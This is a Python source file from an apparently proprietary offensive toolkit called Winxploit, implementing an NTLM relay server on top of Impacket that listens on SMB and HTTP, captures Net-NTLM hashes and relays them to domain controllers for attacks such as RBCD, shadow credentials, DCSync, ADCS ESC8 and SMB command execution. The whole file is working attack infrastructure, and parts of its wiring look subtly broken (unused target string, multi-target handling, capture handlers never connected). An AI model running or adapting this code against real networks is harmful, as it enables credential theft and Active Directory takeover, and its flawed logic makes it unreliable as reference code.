"""
winxploit.relay.server - NTLM Relay Server Engine
===================================================

Core relay server infrastructure using Impacket's ntlmrelayx framework.
Wraps the synchronous Impacket relay servers (SMB, HTTP) into the
Winxploit async ecosystem via background threads.

The :class:`RelayServer` manages:

- SMB and HTTP relay listener lifecycle (start/stop in background threads)
- Relay target configuration and attack type routing
- Captured authentication callback hooks
- Integration with :class:`HashCapture` for Net-NTLM hash storage

**Threading model**: Impacket's relay servers are synchronous and block on
``socketserver.serve_forever()``.  We run each server in a dedicated
``threading.Thread`` and bridge events back to asyncio via
``loop.call_soon_threadsafe()``.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import asyncio
import contextlib
import logging
import threading
import time
from dataclasses import dataclass, field
from enum import StrEnum
from typing import Any, Callable

from winxploit.relay.capture import HashCapture, NetNTLMVersion

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Conditional Impacket relay imports
# ---------------------------------------------------------------------------

try:
    from impacket.examples.ntlmrelayx.servers import SMBRelayServer, HTTPRelayServer
    from impacket.examples.ntlmrelayx.utils.config import NTLMRelayxConfig
    from impacket.examples.ntlmrelayx.utils.targetsutils import TargetsProcessor

    _HAS_RELAY = True
except ImportError:
    _HAS_RELAY = False


def _require_relay() -> None:
    """Raise a clear error if Impacket relay modules are not available."""
    if not _HAS_RELAY:
        raise ImportError(
            "The Impacket relay framework is required.  "
            "Install it with:  pip install impacket"
        )


# ---------------------------------------------------------------------------
# RelayAttack enum
# ---------------------------------------------------------------------------


class RelayAttack(StrEnum):
    """Available relay attack types."""

    LDAP_RBCD = "ldap_rbcd"
    LDAP_SHADOW_CRED = "ldap_shadow_cred"
    LDAP_DCSYNC = "ldap_dcsync"
    ADCS_ESC8 = "adcs_esc8"
    SMB_EXEC = "smb_exec"
    LDAP_ADD_COMPUTER = "ldap_add_computer"
    CAPTURE_ONLY = "capture_only"


# ---------------------------------------------------------------------------
# RelayConfig
# ---------------------------------------------------------------------------


@dataclass(slots=True)
class RelayConfig:
    """Configuration for the relay server.

    Attributes:
        listen_host:   Interface to bind on (``"0.0.0.0"`` for all).
        smb_port:      Port for the SMB relay listener.
        http_port:     Port for the HTTP relay listener.
        enable_smb:    Whether to start the SMB listener.
        enable_http:   Whether to start the HTTP listener.
        targets:       List of relay target URIs (e.g. ``["ldap://dc01.corp.local"]``).
        attack_type:   Which relay attack to execute on successful auth.
        machine_account:   Machine account name for RBCD / add-computer attacks.
        machine_password:  Machine account password.
        template:      ADCS certificate template name for ESC8 attacks.
        command:       Command to execute for SMB exec attacks.
        domain:        Target domain.
        timeout:       Seconds to wait for relay before giving up.
    """

    listen_host: str = "0.0.0.0"
    smb_port: int = 445
    http_port: int = 80
    enable_smb: bool = True
    enable_http: bool = True
    targets: list[str] = field(default_factory=list)
    attack_type: RelayAttack = RelayAttack.LDAP_RBCD
    machine_account: str = ""
    machine_password: str = ""
    template: str = "User"
    command: str = ""
    domain: str = ""
    timeout: int = 300


# ---------------------------------------------------------------------------
# CapturedAuth — represents a single captured authentication
# ---------------------------------------------------------------------------


@dataclass(slots=True)
class CapturedAuth:
    """A single captured NTLM authentication event.

    Attributes:
        username:    Authenticated user (``DOMAIN\\user``).
        domain:      Windows domain of the authenticating user.
        client_ip:   IP address the authentication came from.
        target:      Relay target the auth was forwarded to.
        hash_data:   Raw Net-NTLM hash string (hashcat-compatible).
        relayed:     Whether the authentication was successfully relayed.
        relay_result: Details of the relay attack outcome.
        timestamp:   When the authentication was captured.
    """

    username: str = ""
    domain: str = ""
    client_ip: str = ""
    target: str = ""
    hash_data: str = ""
    relayed: bool = False
    relay_result: dict[str, Any] = field(default_factory=dict)
    timestamp: float = field(default_factory=time.time)

    def to_dict(self) -> dict[str, Any]:
        """Return a JSON-safe dictionary representation."""
        return {
            "username": self.username,
            "domain": self.domain,
            "client_ip": self.client_ip,
            "target": self.target,
            "hash_data": self.hash_data,
            "relayed": self.relayed,
            "relay_result": self.relay_result,
            "timestamp": self.timestamp,
        }


# ---------------------------------------------------------------------------
# RelayServer
# ---------------------------------------------------------------------------


class RelayServer:
    """NTLM relay server that wraps Impacket's relay infrastructure.

    Manages SMB and HTTP relay listeners in background threads and
    provides an async-friendly interface for starting, stopping, and
    monitoring relay operations.

    Usage::

        config = RelayConfig(
            targets=["ldap://dc01.corp.local"],
            attack_type=RelayAttack.LDAP_RBCD,
            machine_account="FAKE01$",
            machine_password="Passw0rd!",
        )
        server = RelayServer(config)
        await server.start()
        # ... wait for coerced auth ...
        await server.stop()

    Attributes:
        config:         Relay server configuration.
        hash_capture:   Net-NTLM hash capture store.
    """

    def __init__(self, config: RelayConfig) -> None:
        _require_relay()

        self.config: RelayConfig = config
        self.hash_capture: HashCapture = HashCapture()

        self._running: bool = False
        self._smb_server: Any | None = None
        self._http_server: Any | None = None
        self._smb_thread: threading.Thread | None = None
        self._http_thread: threading.Thread | None = None
        self._relay_config: Any | None = None
        self._lock: threading.Lock = threading.Lock()

        # Callback hooks
        self._auth_callbacks: list[Callable[[CapturedAuth], None]] = []

        # Captured / relayed auth tracking
        self._captured_auths: list[CapturedAuth] = []
        self._relayed_auths: list[CapturedAuth] = []

    # ------------------------------------------------------------------
    # Properties
    # ------------------------------------------------------------------

    @property
    def is_running(self) -> bool:
        """Whether the relay server is currently active."""
        return self._running

    @property
    def captured_auths(self) -> list[CapturedAuth]:
        """All captured NTLM authentications."""
        return list(self._captured_auths)

    @property
    def relayed_auths(self) -> list[CapturedAuth]:
        """Successfully relayed authentications."""
        return list(self._relayed_auths)

    # ------------------------------------------------------------------
    # Target management
    # ------------------------------------------------------------------

    def add_target(self, target: str, attack: RelayAttack | None = None) -> None:
        """Add a relay target.

        Args:
            target:  Target URI (e.g. ``"ldap://dc01.corp.local"``).
            attack:  Override the default attack type for this target.
        """
        if target not in self.config.targets:
            self.config.targets.append(target)
        if attack is not None:
            self.config.attack_type = attack
        logger.info("Added relay target: %s (attack=%s)", target, attack or self.config.attack_type)

    # ------------------------------------------------------------------
    # Callback registration
    # ------------------------------------------------------------------

    def on_auth_captured(self, callback: Callable[[CapturedAuth], None]) -> None:
        """Register a callback to be invoked when authentication is captured.

        The callback receives a :class:`CapturedAuth` instance.

        Args:
            callback: Callable that accepts a single ``CapturedAuth`` argument.
        """
        self._auth_callbacks.append(callback)
        logger.debug("Registered auth capture callback: %s", callback.__name__)

    # ------------------------------------------------------------------
    # Server lifecycle
    # ------------------------------------------------------------------

    async def start(self) -> None:
        """Start the relay server listeners in background threads.

        Raises:
            RuntimeError: If the server is already running.
            ValueError: If no targets are configured.
        """
        if self._running:
            raise RuntimeError("Relay server is already running")

        if not self.config.targets and self.config.attack_type != RelayAttack.CAPTURE_ONLY:
            raise ValueError(
                "No relay targets configured.  Add targets with add_target() "
                "or set attack_type to CAPTURE_ONLY for hash capture only."
            )

        loop = asyncio.get_running_loop()
        await loop.run_in_executor(None, self._start_sync)

    async def stop(self) -> None:
        """Stop all relay server listeners and clean up threads."""
        if not self._running:
            logger.warning("Relay server is not running")
            return

        loop = asyncio.get_running_loop()
        await loop.run_in_executor(None, self._stop_sync)

    async def wait_for_relay(self, timeout: int | None = None) -> CapturedAuth | None:
        """Wait for a successful relay or until timeout.

        Args:
            timeout: Seconds to wait.  ``None`` uses ``config.timeout``.

        Returns:
            The first successfully relayed authentication, or ``None``
            if the timeout was reached.
        """
        effective_timeout = timeout if timeout is not None else self.config.timeout
        deadline = time.monotonic() + effective_timeout

        while time.monotonic() < deadline:
            if self._relayed_auths:
                return self._relayed_auths[0]

            # Also return if we captured hashes in capture-only mode
            if (
                self.config.attack_type == RelayAttack.CAPTURE_ONLY
                and self._captured_auths
            ):
                return self._captured_auths[0]

            await asyncio.sleep(0.5)

        return None

    # ------------------------------------------------------------------
    # Internal — synchronous server management
    # ------------------------------------------------------------------

    def _start_sync(self) -> None:
        """Start relay servers synchronously (called from executor)."""
        self._relay_config = self._build_ntlmrelayx_config()

        if self.config.enable_smb:
            self._start_smb_server()

        if self.config.enable_http:
            self._start_http_server()

        self._running = True
        logger.info(
            "Relay server started (SMB=%s:%d, HTTP=%s:%d, targets=%d)",
            "ON" if self.config.enable_smb else "OFF",
            self.config.smb_port,
            "ON" if self.config.enable_http else "OFF",
            self.config.http_port,
            len(self.config.targets),
        )

    def _stop_sync(self) -> None:
        """Stop relay servers synchronously (called from executor)."""
        self._running = False

        if self._smb_server is not None:
            with contextlib.suppress(Exception):
                self._smb_server.shutdown()
            self._smb_server = None
            logger.debug("SMB relay server stopped")

        if self._http_server is not None:
            with contextlib.suppress(Exception):
                self._http_server.shutdown()
            self._http_server = None
            logger.debug("HTTP relay server stopped")

        # Wait for threads to finish
        for thread in (self._smb_thread, self._http_thread):
            if thread is not None and thread.is_alive():
                thread.join(timeout=5.0)

        self._smb_thread = None
        self._http_thread = None

        logger.info(
            "Relay server stopped.  Captured=%d, Relayed=%d",
            len(self._captured_auths),
            len(self._relayed_auths),
        )

    def _start_smb_server(self) -> None:
        """Start the SMB relay listener in a background thread."""
        try:
            self._smb_server = SMBRelayServer(self._relay_config)
            self._smb_thread = threading.Thread(
                target=self._run_server,
                args=(self._smb_server, "SMB"),
                daemon=True,
                name="winxploit-relay-smb",
            )
            self._smb_thread.start()
            logger.info("SMB relay listener started on %s:%d", self.config.listen_host, self.config.smb_port)
        except Exception as exc:
            logger.error("Failed to start SMB relay server: %s", exc)
            self._smb_server = None
            raise

    def _start_http_server(self) -> None:
        """Start the HTTP relay listener in a background thread."""
        try:
            self._http_server = HTTPRelayServer(self._relay_config)
            self._http_thread = threading.Thread(
                target=self._run_server,
                args=(self._http_server, "HTTP"),
                daemon=True,
                name="winxploit-relay-http",
            )
            self._http_thread.start()
            logger.info("HTTP relay listener started on %s:%d", self.config.listen_host, self.config.http_port)
        except Exception as exc:
            logger.error("Failed to start HTTP relay server: %s", exc)
            self._http_server = None
            raise

    @staticmethod
    def _run_server(server: Any, name: str) -> None:
        """Serve forever in a background thread."""
        try:
            logger.debug("%s relay server thread running", name)
            server.serve_forever()
        except Exception as exc:
            logger.error("%s relay server thread crashed: %s", name, exc)

    # ------------------------------------------------------------------
    # Internal — Impacket config building
    # ------------------------------------------------------------------

    def _build_ntlmrelayx_config(self) -> Any:
        """Build an ``NTLMRelayxConfig`` from our ``RelayConfig``.

        Maps Winxploit relay config options to the Impacket config
        object expected by ``SMBRelayServer`` and ``HTTPRelayServer``.
        """
        config = NTLMRelayxConfig()

        # Network
        config.setListeningPort(self.config.smb_port)
        config.setInterfaceIp(self.config.listen_host)

        # Targets
        if self.config.targets:
            target_string = ", ".join(self.config.targets)
            targets = TargetsProcessor(
                singleTarget=self.config.targets[0] if len(self.config.targets) == 1 else None,
                targetListFile=None,
                protocolClients=None,
            )
            config.setTargets(targets)

        # Attack-specific config
        config.setMode("RELAY" if self.config.attack_type != RelayAttack.CAPTURE_ONLY else "REFLECTION")

        # SMB-specific
        config.setSMB2Support(True)

        # HTTP port
        config.setHTTPPort(self.config.http_port)

        # LDAP attack options
        if self.config.attack_type in (
            RelayAttack.LDAP_RBCD,
            RelayAttack.LDAP_SHADOW_CRED,
            RelayAttack.LDAP_DCSYNC,
            RelayAttack.LDAP_ADD_COMPUTER,
        ):
            config.setIsADCSAttack(False)

            if self.config.attack_type == RelayAttack.LDAP_ADD_COMPUTER:
                config.setAddComputerAccount(self.config.machine_account or "WINXPLOIT$")

            if self.config.attack_type == RelayAttack.LDAP_RBCD:
                config.setDelegateAccess(True)

        # ADCS attack options
        if self.config.attack_type == RelayAttack.ADCS_ESC8:
            config.setIsADCSAttack(True)
            config.setADCSOptions(self.config.template)

        # SMB exec options
        if self.config.attack_type == RelayAttack.SMB_EXEC:
            if self.config.command:
                config.setExeFile(self.config.command)

        return config

    # ------------------------------------------------------------------
    # Internal — auth capture handling
    # ------------------------------------------------------------------

    def _handle_captured_auth(
        self,
        username: str,
        domain: str,
        client_ip: str,
        hash_data: str,
        ntlm_version: NetNTLMVersion,
    ) -> None:
        """Process a captured NTLM authentication.

        Called from the relay server thread context.  Stores the hash
        and notifies registered callbacks.

        Args:
            username:      The authenticating user.
            domain:        User's domain.
            client_ip:     Source IP of the authentication.
            hash_data:     Raw Net-NTLM hash string.
            ntlm_version:  NTLMv1 or NTLMv2.
        """
        with self._lock:
            auth = CapturedAuth(
                username=username,
                domain=domain,
                client_ip=client_ip,
                hash_data=hash_data,
            )
            self._captured_auths.append(auth)

            # Store in hash capture
            self.hash_capture.add_hash_raw(
                hash_type=ntlm_version,
                raw_hash=hash_data,
                username=username,
                domain=domain,
                source_ip=client_ip,
            )

            logger.info(
                "Captured %s auth: %s\\%s from %s",
                ntlm_version.value,
                domain,
                username,
                client_ip,
            )

            # Notify callbacks
            for callback in self._auth_callbacks:
                with contextlib.suppress(Exception):
                    callback(auth)

    def _handle_relayed_auth(
        self,
        username: str,
        domain: str,
        client_ip: str,
        target: str,
        relay_result: dict[str, Any],
    ) -> None:
        """Process a successful relay.

        Args:
            username:      The relayed user.
            domain:        User's domain.
            client_ip:     Source IP of the authentication.
            target:        Relay target URI.
            relay_result:  Details from the attack handler.
        """
        with self._lock:
            auth = CapturedAuth(
                username=username,
                domain=domain,
                client_ip=client_ip,
                target=target,
                relayed=True,
                relay_result=relay_result,
            )
            self._relayed_auths.append(auth)

            logger.info(
                "Successfully relayed %s\\%s from %s -> %s",
                domain,
                username,
                client_ip,
                target,
            )

            # Notify callbacks
            for callback in self._auth_callbacks:
                with contextlib.suppress(Exception):
                    callback(auth)

    # ------------------------------------------------------------------
    # Summary / stats
    # ------------------------------------------------------------------

    def summary(self) -> dict[str, Any]:
        """Return a summary of relay server activity.

        Returns:
            Dict with keys ``is_running``, ``captured_count``,
            ``relayed_count``, ``captured_auths``, ``relayed_auths``,
            ``hash_count``, ``config``.
        """
        return {
            "is_running": self._running,
            "captured_count": len(self._captured_auths),
            "relayed_count": len(self._relayed_auths),
            "captured_auths": [a.to_dict() for a in self._captured_auths],
            "relayed_auths": [a.to_dict() for a in self._relayed_auths],
            "hash_count": len(self.hash_capture),
            "config": {
                "listen_host": self.config.listen_host,
                "smb_port": self.config.smb_port,
                "http_port": self.config.http_port,
                "enable_smb": self.config.enable_smb,
                "enable_http": self.config.enable_http,
                "targets": self.config.targets,
                "attack_type": str(self.config.attack_type),
            },
        }

    def __repr__(self) -> str:
        return (
            f"<RelayServer running={self._running} "
            f"captured={len(self._captured_auths)} "
            f"relayed={len(self._relayed_auths)} "
            f"attack={self.config.attack_type.value}>"
        )
